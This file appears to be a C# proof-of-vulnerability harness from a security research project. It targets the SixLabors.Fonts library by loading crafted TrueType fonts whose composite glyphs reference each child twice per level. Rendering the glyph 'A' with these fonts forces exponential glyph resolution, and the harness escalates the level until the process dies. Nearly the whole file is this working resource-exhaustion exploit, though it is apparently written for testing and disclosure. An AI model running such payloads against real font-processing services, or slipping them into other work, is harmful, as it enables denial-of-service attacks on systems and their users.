// PoV — SixLabors.Fonts, composite-glyph DAG. Uses the shared NuGet harness (ttt/nuget/Ttt.PovRunner):
// generate g(n), consume, one line per level until the consumer dies or the watchdog fires.
//
//   dotnet run                      escalate g(1), g(2), ...
//   dotnet run -- --emit ../input   (not used here: see below)
//
// Built from the .NET TTT finding for this loader (results/ttt-analysis.txt): the self-referential
// glyph composite and the TrueType glyph-rendering recursion reachable from text layout. The payload
// is a TTF whose top glyph is a composite glyph referencing a composite glyph referencing ... a leaf,
// with each level referencing its child twice (a shared-node DAG: N^L leaf resolutions, linear stack
// depth L). Same composite-glyph-dag payload family as the mvn fontbox / go sfnt / go typesetting
// instances.
//
// NOTE ON GENERATION: SixLabors.Fonts 3.x refuses to compile without a license, so this PoV cannot be
// built or run in an unlicensed environment, and the harness's C#-side --emit cannot run either. The
// committed input/ payloads are therefore produced by the bundled fontTools generator
// (pov/make_dag_ttf.py), independently of this project. Generate(level) below simply loads the
// committed payload for that level, so on a licensed host the escalation runs over the real files.
using Ttt.PovRunner;
using SixLabors.Fonts;

static byte[] Generate(int level)
{
    var n = Math.Max(1, level);
    // Committed payloads live in ../input relative to this project (the escalation range is bounded by
    // the committed files; regenerate with pov/make_dag_ttf.py for higher levels).
    var path = Path.Combine(AppContext.BaseDirectory, "..", "..", "..", "..", "input",
        $"composite-glyph-dag-{n}.ttf");
    if (!File.Exists(path))
        throw new FileNotFoundException(
            $"no committed payload at {path}; regenerate with pov/make_dag_ttf.py for higher levels");
    return File.ReadAllBytes(path);
}

static void Consume(byte[] data)
{
    // Load the font and lay out / render the top glyph (codepoint 'A'), which expands the composite
    // glyph tree — the operation the analysis flagged as the triggered traversal.
    using var ms = new MemoryStream(data);
    var family = new FontCollection().Add(ms);
    var font = family.CreateFont(72f);
    var options = new TextOptions(font);
    _ = TextMeasurer.MeasureSize("A", options);
}

return BoundedRunner.Run(args, Generate, Consume, "composite-glyph-dag-{0}.ttf");
